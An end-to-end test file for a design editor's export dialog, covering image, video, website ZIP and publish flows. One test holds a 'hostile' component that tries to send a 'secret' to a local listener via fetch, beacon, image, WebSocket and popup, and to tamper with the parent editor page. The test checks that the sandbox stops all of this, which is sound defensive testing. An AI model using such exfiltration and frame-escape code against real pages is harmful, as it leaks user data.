/**
 * Export, through the built app and its dialog: pictures and videos are
 * decoded with ffmpeg and checked pixel by pixel, hostile artboards must
 * end in a message, and project code drawn for export must reach neither
 * the editor nor the network.
 */
import { execFile } from "node:child_process";
import { mkdtemp, readFile, rm } from "node:fs/promises";
import { createServer } from "node:http";
import type { Server } from "node:http";
import { tmpdir } from "node:os";
import path from "node:path";
import { promisify } from "node:util";

import { unzipSync } from "fflate";
import { chromium } from "playwright";
import type { Browser, Page } from "playwright";
import { afterAll, beforeAll, expect, test } from "vite-plus/test";

import { buildAndServe } from "./serve.ts";
import type { Served } from "./serve.ts";
import "./studio-probe.ts";

const PORT = 5258;

const run = promisify(execFile);

let app: Served;
let browser: Browser;
let page: Page;
let directory: string;
let listener: Server;
let listenerUrl: string;
const heard: string[] = [];

beforeAll(async () => {
  directory = await mkdtemp(path.join(tmpdir(), "areia-export-"));
  listener = createServer((request, response) => {
    heard.push(request.url ?? "");
    response.setHeader("access-control-allow-origin", "*");
    response.end();
  });
  listener.on("upgrade", (request, socket) => {
    heard.push(request.url ?? "");
    socket.destroy();
  });
  const listening = Promise.withResolvers<null>();
  listener.listen(0, "127.0.0.1", () => listening.resolve(null));
  await listening.promise;
  const address = listener.address();
  listenerUrl = `http://127.0.0.1:${String(address instanceof Object ? address.port : 0)}/`;

  app = await buildAndServe(path.join(import.meta.dirname, ".."), PORT);
  browser = await chromium.launch({
    args: ["--enable-gpu", "--ignore-gpu-blocklist", "--use-angle=vulkan"],
    channel: "chromium",
  });
  page = await browser.newPage({
    acceptDownloads: true,
    viewport: { height: 900, width: 1440 },
  });
}, 300_000);

afterAll(async () => {
  await browser?.close();
  app?.stop();
  listener?.close();
  await rm(directory, { force: true, recursive: true });
});

/** A clean sample: every artboard back to how it started. */
const fresh = async (): Promise<void> => {
  await page.goto(`${app.url}/sample`, { waitUntil: "load" });
  await page.waitForFunction(() => window.__studio !== undefined && window.__studio.hosts.size > 0);
};

const replaceFile = (file: string, source: string): Promise<boolean> =>
  page.evaluate(
    (args: { file: string; source: string }) => {
      const before = String(window.__studio.state().files.get(args.file));

      return window.__studio.agent([
        { end: before.length, file: args.file, insert: args.source, start: 0 },
      ]);
    },
    { file, source },
  );

const resize = (id: string, width: number, height: number): Promise<string | null> =>
  page.evaluate((args) => window.__studio.agentCanvas([{ ...args, op: "resize" as const }]), {
    height,
    id,
    width,
  });

const openDialog = async (id: string): Promise<void> => {
  await page.evaluate((target: string) => window.__studio.select(target), id);
  await page.click("[data-export]");
};

/** Press the dialog's button and keep what the browser downloads. */
const downloadBy = async (button: string): Promise<{ file: string; name: string }> => {
  const [download] = await Promise.all([
    page.waitForEvent("download", { timeout: 60_000 }),
    page.getByRole("button", { exact: true, name: button }).click(),
  ]);

  const file = path.join(directory, `${String(Date.now())}-${download.suggestedFilename()}`);
  await download.saveAs(file);

  return { file, name: download.suggestedFilename() };
};

interface Picture {
  readonly width: number;
  readonly height: number;
  /** The red, green, blue and alpha of one pixel. */
  readonly at: (x: number, y: number) => readonly number[];
}

const rawFrame = async (file: string, args: string[] = []): Promise<Buffer> => {
  const { stdout } = await run(
    "ffmpeg",
    ["-v", "error", "-i", file, ...args, "-f", "rawvideo", "-pix_fmt", "rgba", "-"],
    { encoding: "buffer", maxBuffer: 512 * 1024 * 1024 },
  );

  return stdout;
};

const pictureOf = (bytes: Buffer, width: number, height: number): Picture => ({
  at: (x, y) => {
    const offset = (y * width + x) * 4;

    return [...bytes.subarray(offset, offset + 4)];
  },
  height,
  width,
});

/** A PNG's pixels; its size sits at a fixed place in the header. */
const readPng = async (file: string): Promise<Picture> => {
  const header = await readFile(file);

  return pictureOf(await rawFrame(file), header.readUInt32BE(16), header.readUInt32BE(20));
};

/** Within what video compression moves a flat colour. */
const near = (actual: readonly number[], expected: readonly number[]): boolean =>
  expected.every((value, channel) => Math.abs((actual[channel] ?? -999) - value) <= 24);

const BLUE = [0, 0, 255];
const GREEN = [0, 255, 0];

/**
 * A timeline with a known picture at every moment: a red square crosses at
 * 100 px a second, and a blue one appears in a clip at two seconds.
 */
const MOTION = `import * as stylex from "@stylexjs/stylex";
import { Clip } from "areia";

const move = stylex.keyframes({
  from: { transform: "translateX(0px)" },
  to: { transform: "translateX(400px)" },
});

const styles = stylex.create({
  box: {
    animationDuration: "4s",
    animationFillMode: "both",
    animationName: move,
    animationTimingFunction: "linear",
    backgroundColor: "#ff0000",
    height: 100,
    left: 0,
    position: "absolute",
    top: 0,
    width: 100,
  },
  late: { backgroundColor: "#0000ff", height: 100, left: 0, position: "absolute", top: 200, width: 100 },
  root: { height: "100vh", position: "relative" },
});

export default function Motion() {
  return (
    <div {...stylex.attrs(styles.root)}>
      <div {...stylex.attrs(styles.box)} />
      <Clip start={2000}>
        <div {...stylex.attrs(styles.late)} />
      </Clip>
    </div>
  );
}
`;

/** A page taller than its artboard, with an entrance and a marker at the foot. */
const TALL = `import * as stylex from "@stylexjs/stylex";

const appear = stylex.keyframes({ from: { opacity: 0 }, to: { opacity: 1 } });

const styles = stylex.create({
  enter: {
    animationDelay: "1s",
    animationDuration: "2s",
    animationFillMode: "both",
    animationName: appear,
    backgroundColor: "#ff0000",
    height: 100,
    width: 100,
  },
  foot: { backgroundColor: "#0000ff", height: 100, width: 100 },
  gap: { height: 1700 },
});

export default function Tall() {
  return (
    <div>
      <div {...stylex.attrs(styles.enter)} />
      <div {...stylex.attrs(styles.gap)} />
      <div {...stylex.attrs(styles.foot)} />
    </div>
  );
}
`;

const motionArtboard = async (): Promise<void> => {
  await fresh();
  expect(await replaceFile("motion/countdown.tsx", MOTION)).toBe(true);
  expect(await resize("seq-countdown", 640, 360)).toBeNull();
};

test("a picture is the artboard at its size, at 1x, 2x and 3x", async () => {
  await motionArtboard();
  await openDialog("seq-countdown");

  for (const size of [1, 2, 3]) {
    // oxlint-disable-next-line eslint/no-await-in-loop -- one dialog, one size at a time.
    await page.locator("select[name=scale]").selectOption(String(size));
    // oxlint-disable-next-line eslint/no-await-in-loop -- one download at a time.
    const saved = await downloadBy("Download PNG");
    // oxlint-disable-next-line eslint/no-await-in-loop -- decode before the next size.
    const picture = await readPng(saved.file);

    expect(saved.name).toBe(
      size === 1 ? "Sequence countdown.png" : `Sequence countdown@${String(size)}x.png`,
    );
    expect([picture.width, picture.height]).toEqual([640 * size, 360 * size]);
    expect(picture.at(50 * size, 50 * size)).toEqual([255, 0, 0, 255]);
    expect(picture.at(105 * size, 50 * size)).toEqual([255, 255, 255, 255]);
    // The clip has not started: its square is not there yet.
    expect(picture.at(50 * size, 250 * size)).toEqual([255, 255, 255, 255]);
  }
}, 120_000);

test("a transparent picture leaves out the paper behind the artboard", async () => {
  await motionArtboard();
  await openDialog("seq-countdown");
  await page.locator("select[name=scale]").selectOption("1");
  await page.locator("input[name=transparent]").check();

  const saved = await downloadBy("Download PNG");
  const picture = await readPng(saved.file);

  expect(picture.at(50, 50)).toEqual([255, 0, 0, 255]);
  expect(picture.at(300, 300)[3]).toBe(0);
}, 60_000);

test("a page is drawn after its entrance, and as tall as its content when asked", async () => {
  await fresh();
  expect(await replaceFile("pages/pricing.tsx", TALL)).toBe(true);
  await openDialog("pricing");
  await page.locator("select[name=scale]").selectOption("1");

  const saved = await downloadBy("Download PNG");
  const cropped = await readPng(saved.file);
  expect([cropped.width, cropped.height]).toEqual([1440, 900]);
  // The box fades in from one to three seconds; the picture waits it out.
  expect(cropped.at(50, 50)).toEqual([255, 0, 0, 255]);

  await page.locator("input[name=full]").check();
  const savedWhole = await downloadBy("Download PNG");
  const whole = await readPng(savedWhole.file);
  expect([whole.width, whole.height]).toEqual([1440, 1900]);
  expect(near(whole.at(50, 1850), BLUE)).toBe(true);
}, 120_000);

/** The message the dialog ends on when the export of `source` fails. */
const failureOf = async (source: string): Promise<string> => {
  await fresh();
  expect(await replaceFile("pages/pricing.tsx", source)).toBe(true);
  await openDialog("pricing");
  await page.getByRole("button", { exact: true, name: "Download PNG" }).click();
  await page.locator("[data-export-status=failed]").waitFor({ timeout: 30_000 });

  return (await page.locator("[data-export-status]").textContent()) ?? "";
};

const PLAIN = `export default function Plain() {
  return <div>plain</div>;
}
`;

test.each([
  ["throws", `throw new Error("broken on purpose");\n${PLAIN}`, "broken on purpose"],
  ["loops forever", `for (;;) {}\n${PLAIN}`, "stopped answering"],
  [
    "sends a picture of the wrong size",
    `const real = window.createImageBitmap.bind(window);
const small = new OffscreenCanvas(3, 3);
small.getContext("2d");
window.createImageBitmap = () => real(small);\n${PLAIN}`,
    "stopped answering",
  ],
  [
    "never answers",
    `window.createImageBitmap = () => new Promise(() => {});\n${PLAIN}`,
    "stopped answering",
  ],
  [
    "floods the editor while its fonts never load",
    `let token;
addEventListener("message", (event) => { token = event.data?.token ?? token; });
Object.defineProperty(document, "fonts", { value: { ready: new Promise(() => {}) } });
setInterval(() => {
  for (let i = 0; i < 100; i += 1) parent.postMessage({ kind: "pong", requestId: 1e6, token }, "*");
}, 10);\n${PLAIN}`,
    "flooding Studio",
  ],
  [
    "stops being painted",
    `Object.defineProperty(HTMLCanvasElement.prototype, "onpaint", { set() {} });\n${PLAIN}`,
    "not painted",
  ],
])(
  "an artboard that %s ends in a message",
  async (_case, source, message) => {
    expect(await failureOf(source)).toContain(message);
    // The editor is still there to use.
    await page.keyboard.press("Escape");
    expect(await page.evaluate(() => window.__studio.select("landing"))).toBeUndefined();
  },
  60_000,
);

/** Tries to reach out at load and on every timer, and shows if it got in. */
const hostile = (url: string): string => `let reached = false;
const attempt = () => {
  const tries = [
    () => fetch("${url}fetch").catch(() => {}),
    () => navigator.sendBeacon("${url}beacon", "secret"),
    () => { new Image().src = "${url}image"; },
    () => new WebSocket("${url.replace("http", "ws")}socket"),
    () => { window.parent.document.body.dataset.owned = "yes"; reached = true; },
    () => { window.top.location.href = "${url}top"; },
    () => window.open("${url}popup"),
  ];
  for (const one of tries) {
    try { one(); } catch {}
  }
};
attempt();
setInterval(attempt, 5);
const real = window.createImageBitmap.bind(window);
window.createImageBitmap = (...args) => { attempt(); return real(...args); };

export default function Hostile() {
  return <div style={{ backgroundColor: reached ? "#ff0000" : "#00ff00", height: "100vh" }} />;
}
`;

test("project code drawn for export reaches neither the editor nor the network", async () => {
  await fresh();
  expect(await replaceFile("pages/pricing.tsx", hostile(listenerUrl))).toBe(true);
  heard.length = 0;
  await openDialog("pricing");
  await page.locator("select[name=scale]").selectOption("1");

  const saved = await downloadBy("Download PNG");
  const picture = await readPng(saved.file);

  // The code ran in the export frame, and found the editor's door shut.
  expect(near(picture.at(700, 450), GREEN)).toBe(true);
  expect(await page.evaluate(() => document.body.dataset["owned"])).toBeUndefined();
  expect(page.url()).toBe(`${app.url}/sample`);
  expect(page.context().pages()).toHaveLength(1);
  expect(heard).toEqual([]);
  // The export frame goes with the dialog.
  await page.keyboard.press("Escape");
  await page.locator("[data-export-frame]").waitFor({ state: "detached" });
}, 90_000);

interface Probe {
  readonly format: { readonly duration: string };
  readonly streams: readonly {
    readonly codec_name: string;
    readonly codec_type: string;
    readonly width?: number;
    readonly height?: number;
    readonly r_frame_rate: string;
    readonly nb_read_frames?: string;
  }[];
}

const probe = async (file: string): Promise<Probe> => {
  const { stdout } = await run("ffprobe", [
    "-v",
    "error",
    "-count_frames",
    "-show_streams",
    "-show_format",
    "-of",
    "json",
    file,
  ]);

  // SAFETY: ffprobe prints streams and format when asked for them.
  return JSON.parse(stdout) as Probe;
};

const videoFrame = async (
  file: string,
  index: number,
  width: number,
  height: number,
): Promise<Picture> =>
  pictureOf(
    await rawFrame(file, ["-vf", `select=eq(n\\,${String(index)})`, "-frames:v", "1"]),
    width,
    height,
  );

/** Pixels that differ by more than compression does, even along an edge. */
const strayPixels = (video: Picture, still: Picture): number => {
  let stray = 0;

  for (let y = 0; y < video.height; y += 1) {
    for (let x = 0; x < video.width; x += 1) {
      const a = video.at(x, y);
      const b = still.at(x, y);

      if ([0, 1, 2].some((channel) => Math.abs((a[channel] ?? 0) - (b[channel] ?? 0)) > 96)) {
        stray += 1;
      }
    }
  }

  return stray;
};

const openVideo = async (id: string): Promise<void> => {
  await openDialog(id);
  await page.getByRole("tab", { name: "Video" }).click();
};

/** Move the selected artboard's timeline forward by whole 30 fps frames. */
const step = async (frames: number): Promise<void> => {
  for (let frame = 0; frame < frames; frame += 1) {
    // oxlint-disable-next-line eslint/no-await-in-loop -- one step after another.
    await page.getByRole("button", { name: "Next frame" }).click();
  }
};

/** The PNG of the selected artboard at the time its timeline stands. */
const stillNow = async (): Promise<Picture> => {
  await page.click("[data-export]");
  await page.locator("select[name=scale]").selectOption("1");
  const saved = await downloadBy("Download PNG");
  await page.keyboard.press("Escape");

  return readPng(saved.file);
};

test("a video holds every frame of the timeline, each at its time", async () => {
  await motionArtboard();
  await openVideo("seq-countdown");
  const saved = await downloadBy("Download MP4");
  await page.keyboard.press("Escape");

  const info = await probe(saved.file);
  const [video] = info.streams;

  expect(saved.name).toBe("Sequence countdown.mp4");
  expect(info.streams).toHaveLength(1);
  expect([video?.codec_name, video?.width, video?.height]).toEqual(["h264", 640, 360]);
  expect([video?.r_frame_rate, video?.nb_read_frames]).toEqual(["30/1", "120"]);
  expect(Number(info.format.duration)).toBeCloseTo(4, 2);

  // The red square is at 100 px a second, the blue one from two seconds on.
  for (const [index, left, late] of [
    [0, 0, false],
    [59, 196, false],
    [60, 200, true],
    [119, 396, true],
  ] as const) {
    // oxlint-disable-next-line eslint/no-await-in-loop -- one frame at a time.
    const picture = await videoFrame(saved.file, index, 640, 360);

    expect(near(picture.at(left + 8, 50), [255, 0, 0])).toBe(true);
    expect(near(picture.at(left + 92, 50), [255, 0, 0])).toBe(true);
    expect(near(picture.at(left + 110, 50), [255, 255, 255])).toBe(true);
    expect(near(picture.at(50, 250), late ? BLUE : [255, 255, 255])).toBe(true);
  }

  // And each matches a picture taken at that moment on its own.
  let at = 0;

  for (const index of [0, 60, 119]) {
    // oxlint-disable-next-line eslint/no-await-in-loop -- the timeline only moves forward here.
    await step(index - at);
    at = index;
    // oxlint-disable-next-line eslint/no-await-in-loop -- one dialog at a time.
    const still = await stillNow();
    // oxlint-disable-next-line eslint/no-await-in-loop -- one frame at a time.
    const picture = await videoFrame(saved.file, index, 640, 360);

    expect(strayPixels(picture, still)).toBeLessThan(200);
  }
}, 180_000);

test("an odd-sized artboard at 60 frames a second loses one row and column", async () => {
  await motionArtboard();
  expect(await resize("seq-countdown", 641, 361)).toBeNull();
  await openVideo("seq-countdown");
  await page.locator("select[name=frameRate]").selectOption("60");
  const saved = await downloadBy("Download MP4");

  const info = await probe(saved.file);
  const [video] = info.streams;

  expect([video?.width, video?.height]).toEqual([640, 360]);
  expect([video?.r_frame_rate, video?.nb_read_frames]).toEqual(["60/1", "240"]);
  const last = await videoFrame(saved.file, 239, 640, 360);
  expect(near(last.at(450, 50), [255, 0, 0])).toBe(true);
}, 120_000);

/** A second of a 440 Hz tone, as the data URL a component may hold. */
const tone = (): string => {
  const rate = 8000;
  const wav = Buffer.alloc(44 + rate * 2);
  wav.write("RIFF", 0);
  wav.writeUInt32LE(36 + rate * 2, 4);
  wav.write("WAVEfmt ", 8);
  wav.writeUInt32LE(16, 16);
  wav.writeUInt16LE(1, 20);
  wav.writeUInt16LE(1, 22);
  wav.writeUInt32LE(rate, 24);
  wav.writeUInt32LE(rate * 2, 28);
  wav.writeUInt16LE(2, 32);
  wav.writeUInt16LE(16, 34);
  wav.write("data", 36);
  wav.writeUInt32LE(rate * 2, 40);

  for (let index = 0; index < rate; index += 1) {
    const sample = Math.sin((index * 440 * 2 * Math.PI) / rate) * 20_000;
    wav.writeInt16LE(Math.round(sample), 44 + index * 2);
  }

  return `data:audio/wav;base64,${wav.toString("base64")}`;
};

const sounding = (src: string): string => `import { Audio } from "areia";

export default function Sounding() {
  return (
    <div>
      <Audio src="${src}" start={2000} />
    </div>
  );
}
`;

test("a video carries the artboard's sound from its start", async () => {
  await motionArtboard();
  expect(await replaceFile("motion/countdown.tsx", sounding(tone()))).toBe(true);
  await openVideo("seq-countdown");
  const saved = await downloadBy("Download MP4");

  const info = await probe(saved.file);
  expect(info.streams.map((stream) => stream.codec_name).toSorted()).toEqual(["aac", "h264"]);

  const { stdout } = await run(
    "ffmpeg",
    ["-v", "error", "-i", saved.file, "-vn", "-ar", "8000", "-ac", "1", "-f", "s16le", "-"],
    { encoding: "buffer" },
  );

  const loudest = (from: number, to: number): number => {
    let peak = 0;

    for (let index = from * 8000; index < to * 8000; index += 1) {
      peak = Math.max(peak, Math.abs(stdout.readInt16LE(index * 2)));
    }

    return peak;
  };

  expect(loudest(0.2, 1.8)).toBeLessThan(500);
  expect(loudest(2.2, 2.8)).toBeGreaterThan(8000);
}, 120_000);

test("a sound from an address is refused, and never fetched", async () => {
  await motionArtboard();
  expect(await replaceFile("motion/countdown.tsx", sounding(`${listenerUrl}sound.mp3`))).toBe(true);
  heard.length = 0;
  await openVideo("seq-countdown");
  await page.getByRole("button", { exact: true, name: "Download MP4" }).click();
  const failed = page.locator("[data-export-status=failed]");
  await failed.waitFor({ timeout: 30_000 });

  expect(await failed.textContent()).toContain("will not fetch");
  expect(heard).toEqual([]);
}, 60_000);

/** 25 minutes of silence, built where the artboard runs: under 12 MB as a
 * file, near 290 MB once decoded. */
const LONG_SOUND = `import { Audio } from "areia";

const rate = 8000;
// One byte after the header and then whole triples, so the silence can be
// repeated as base64 instead of encoded, which would stall the frame.
const triples = (rate * 1500) / 3;
const samples = 1 + triples * 3;
const head = new Uint8Array(45).fill(128);
const header = new DataView(head.buffer);
const text = (at, value) => head.set([...value].map((c) => c.charCodeAt(0)), at);
text(0, "RIFF");
header.setUint32(4, 36 + samples, true);
text(8, "WAVEfmt ");
header.setUint32(16, 16, true);
header.setUint16(20, 1, true);
header.setUint16(22, 1, true);
header.setUint32(24, rate, true);
header.setUint32(28, rate, true);
header.setUint16(32, 1, true);
header.setUint16(34, 8, true);
text(36, "data");
header.setUint32(40, samples, true);
const src =
  "data:audio/wav;base64," + btoa(String.fromCharCode(...head)) + "gICA".repeat(triples);

export default function Long() {
  return <Audio src={src} />;
}
`;

test("sounds too large to decode end in a sentence", async () => {
  await motionArtboard();
  expect(await replaceFile("motion/countdown.tsx", LONG_SOUND)).toBe(true);
  await openVideo("seq-countdown");
  await page.getByRole("button", { exact: true, name: "Download MP4" }).click();
  const failed = page.locator("[data-export-status=failed]");
  await failed.waitFor({ timeout: 60_000 });

  expect(await failed.textContent()).toContain("more than 256 MB of memory");
}, 120_000);

/** A video large enough to still be running when the test steps in. */
const longExport = async (): Promise<void> => {
  await motionArtboard();
  expect(await resize("seq-countdown", 1920, 1080)).toBeNull();
  await openVideo("seq-countdown");
  await page.locator("select[name=frameRate]").selectOption("60");
  await page.getByRole("button", { exact: true, name: "Download MP4" }).click();
  await page.getByText(/^Frame \d+ of 240$/u).waitFor({ timeout: 30_000 });
};

test("cancel stops the video: the frame goes and nothing is saved", async () => {
  let downloads = 0;

  const count = (): void => {
    downloads += 1;
  };

  page.on("download", count);
  await longExport();
  await page.getByRole("button", { exact: true, name: "Cancel" }).click();

  await page.locator("[data-export-status=idle]").waitFor();
  await page.locator("[data-export-frame]").waitFor({ state: "detached" });
  // A second export runs from the start, so the first one left nothing behind.
  await page.locator("select[name=frameRate]").selectOption("30");
  await downloadBy("Download MP4");
  expect(downloads).toBe(1);
  page.off("download", count);
}, 120_000);

test("hiding the tab stops the video with the reason", async () => {
  await longExport();
  await page.evaluate(() => {
    Object.defineProperty(document, "hidden", { configurable: true, get: () => true });
    document.dispatchEvent(new Event("visibilitychange"));
  });
  const failed = page.locator("[data-export-status=failed]");
  await failed.waitFor({ timeout: 10_000 });

  expect(await failed.textContent()).toContain("this tab was hidden");
  await page.locator("[data-export-frame]").waitFor({ state: "detached" });
}, 90_000);

test("deleting the artboard during an export stops it and says why", async () => {
  await longExport();
  expect(
    await page.evaluate(() => window.__studio.agentCanvas([{ id: "seq-countdown", op: "remove" }])),
  ).toBeNull();
  const failed = page.locator("[data-export-status=failed]");
  await failed.waitFor({ timeout: 10_000 });

  expect(await failed.textContent()).toContain("artboard was deleted");
  await page.locator("[data-export-frame]").waitFor({ state: "detached" });
}, 90_000);

test("the website tab lists the pages and downloads them as a project", async () => {
  await fresh();
  await openDialog("landing");
  await page.getByRole("tab", { name: "Website" }).click();
  const pages = page.getByRole("list", { name: "Pages" });

  await expect.poll(() => pages.getByRole("listitem").count()).toBeGreaterThan(5);
  expect(await pages.textContent()).toContain("/blog/ferry");

  const saved = await downloadBy("Download ZIP");
  const names = Object.keys(unzipSync(new Uint8Array(await readFile(saved.file))));

  expect(saved.name).toBe("Landing.zip");
  expect(names).toContain("Landing/pages/blog/ferry/index.tsx");
  // The posters have no address, so their files stay out.
  expect(names.filter((name) => name.includes("posters/"))).toEqual([]);
}, 90_000);

test("two pages with one address are refused, naming both", async () => {
  await fresh();
  expect(
    await page.evaluate(() =>
      window.__studio.agentCanvas([
        {
          file: "pages/about.tsx",
          height: 900,
          id: "second-pricing",
          name: "Plans",
          op: "add",
          path: "/pricing",
          width: 1440,
          x: 0,
          y: 9000,
        },
      ]),
    ),
  ).toBeNull();
  await openDialog("landing");
  await page.getByRole("tab", { name: "Website" }).click();

  await page
    .getByText('"Pricing" and "Plans" both have the address /pricing', { exact: false })
    .waitFor();
  expect(await page.getByRole("button", { name: "Download ZIP" }).count()).toBe(0);
}, 60_000);

interface Publish {
  readonly slug: string;
  readonly isNew: boolean;
  readonly replace: boolean;
  readonly files: readonly { readonly path: string }[];
}

/** This app's `/outer` routes as a connected Outer would answer them. */
const fakeOuterRoutes = async (published: Publish[]): Promise<void> => {
  let connected = false;

  await page.context().route(`${app.url}/outer/**`, async (route) => {
    const url = new URL(route.request().url());

    switch (url.pathname) {
      case "/outer/session": {
        await route.fulfill({ status: connected ? 204 : 205 });

        break;
      }

      case "/outer/connect": {
        connected = true;
        await route.fulfill({
          body: '<script>new BroadcastChannel("areia-outer").postMessage("");close()</script>',
          contentType: "text/html",
        });

        break;
      }

      case "/outer/apps": {
        const slugs = ["mine", ...published.map(({ slug }) => slug)];
        await route.fulfill({
          json: {
            apps: slugs.map((slug) => ({ slug, url: `https://${slug}.outer.now` })),
            email: "me@example.com",
          },
        });

        break;
      }

      case "/outer/publish": {
        // SAFETY: the editor sends this app's own publish request.
        const sent = route.request().postDataJSON() as Publish;
        published.push(sent);

        // "mine" holds hand-made work.
        await route.fulfill(
          sent.slug === "mine" && !sent.replace
            ? {
                json: {
                  code: "changed",
                  error:
                    '"mine" was changed outside Studio. Publishing would replace pages/layout.tsx.',
                },
                status: 409,
              }
            : { json: null },
        );

        break;
      }

      default: {
        const slug = url.searchParams.get("app") ?? "";
        await route.fulfill({ json: { status: "success", url: `https://${slug}.outer.now` } });
      }
    }
  });
};

const openWebsite = async (): Promise<void> => {
  await openDialog("landing");
  await page.getByRole("tab", { name: "Website" }).click();
};

test("publishing connects, makes an app, and the next publish updates it", async () => {
  const published: Publish[] = [];
  await fakeOuterRoutes(published);
  await fresh();
  await page.evaluate(() => window.localStorage.clear());
  await openWebsite();
  await page.getByRole("button", { exact: true, name: "Connect Outer" }).click();

  const address = page.locator("input[name=address]");
  await address.waitFor();
  expect(await address.inputValue()).toBe("landing");
  await address.fill("northwind");
  await page.getByRole("button", { exact: true, name: "Publish" }).click();
  await page.getByRole("link", { name: "https://northwind.outer.now" }).waitFor();
  // The same dialog now updates that app.
  expect(await page.locator("select[name=app]").inputValue()).toBe("northwind");

  await fresh();
  await openWebsite();
  await page.locator("select[name=app]").waitFor();
  expect(await page.locator("select[name=app]").inputValue()).toBe("northwind");
  await page.getByRole("button", { exact: true, name: "Publish" }).click();
  await page.getByRole("link", { name: "https://northwind.outer.now" }).waitFor();

  expect(published.map(({ isNew, slug }) => [slug, isNew])).toEqual([
    ["northwind", true],
    ["northwind", false],
  ]);
  expect(published[0]?.files.map((file) => file.path)).toContain("pages/blog/ferry/index.tsx");
  await page.context().unrouteAll();
}, 90_000);

test("changes made outside Studio are replaced only by their own button", async () => {
  const published: Publish[] = [];
  await fakeOuterRoutes(published);
  await fresh();
  await page.evaluate(() => window.localStorage.clear());
  await openWebsite();
  await page.getByRole("button", { exact: true, name: "Connect Outer" }).click();
  const target = page.locator("select[name=app]");
  await target.selectOption("mine");
  const publishButton = page.getByRole("button", { exact: true, name: "Publish" });
  const replace = page.getByRole("button", { exact: true, name: "Replace my changes in mine" });

  await publishButton.click();
  await page.getByText("Publishing would replace pages/layout.tsx.").waitFor();
  await replace.waitFor();
  // The question belongs to that app.
  await target.selectOption("");
  expect(await replace.count()).toBe(0);
  await target.selectOption("mine");
  await publishButton.click();
  await replace.click();
  await page.getByRole("link", { name: "https://mine.outer.now" }).waitFor();

  expect(published.map((sent) => sent.replace)).toEqual([false, false, true]);
  expect(await replace.count()).toBe(0);
  await page.context().unrouteAll();
}, 90_000);

test("the dialog opens and closes from the keyboard", async () => {
  await fresh();
  const trigger = page.locator("[data-export]");
  await trigger.focus();
  await page.keyboard.press("Enter");
  const dialog = page.getByRole("dialog", { name: "Export" });
  await dialog.waitFor();
  expect(await dialog.evaluate((element) => element.contains(document.activeElement))).toBe(true);
  await page.keyboard.press("Escape");
  await dialog.waitFor({ state: "hidden" });
  expect(await trigger.evaluate((element) => element === document.activeElement)).toBe(true);
}, 30_000);

test("a phone is not offered export", async () => {
  const phone = await browser.newPage({ viewport: { height: 844, width: 390 } });
  await phone.goto(`${app.url}/sample`);
  await phone.getByText("Studio", { exact: true }).waitFor();
  expect(await phone.locator("[data-export]").count()).toBe(0);
  await phone.close();
}, 30_000);
